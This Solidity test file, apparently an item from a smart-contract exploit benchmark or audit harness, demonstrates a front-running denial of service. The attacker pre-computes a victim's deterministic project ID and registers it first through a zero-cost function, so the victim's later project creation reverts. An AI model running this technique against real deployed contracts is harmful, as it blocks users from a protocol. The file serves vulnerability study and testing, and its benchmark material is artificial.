// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_190_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        address user1 = address(0x1111);
        address user2 = address(0x2222);
        _attacker(attacker);
        _victim(user1);
        _victim(user2);
        _protocol(address(blueprint));

        // Admin setup: enable mockToken as payment with zero create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        // Probe before: user1 creates a project via createProjectID (must succeed)
        bytes memory data = abi.encodeWithSelector(blueprint.createProjectID.selector);
        vm.prank(user1);
        bool okBefore = _probe("createProjectID", address(blueprint), data);
        assertTrue(okBefore, "before should succeed");

        // Attacker pre-creates user2's deterministic projectId via zero-cost createAgentWithToken
        bytes32 pid2 = keccak256(abi.encodePacked(block.timestamp, user2, block.chainid));
        vm.prank(attacker);
        blueprint.createAgentWithToken(pid2, "proposal", address(0), "url", address(mockToken));

        // Probe after: user2's createProjectID collides and reverts
        vm.prank(user2);
        bool okAfter = _probe("createProjectID", address(blueprint), data);
        assertFalse(okAfter, "after should revert due to collision");
    }
}
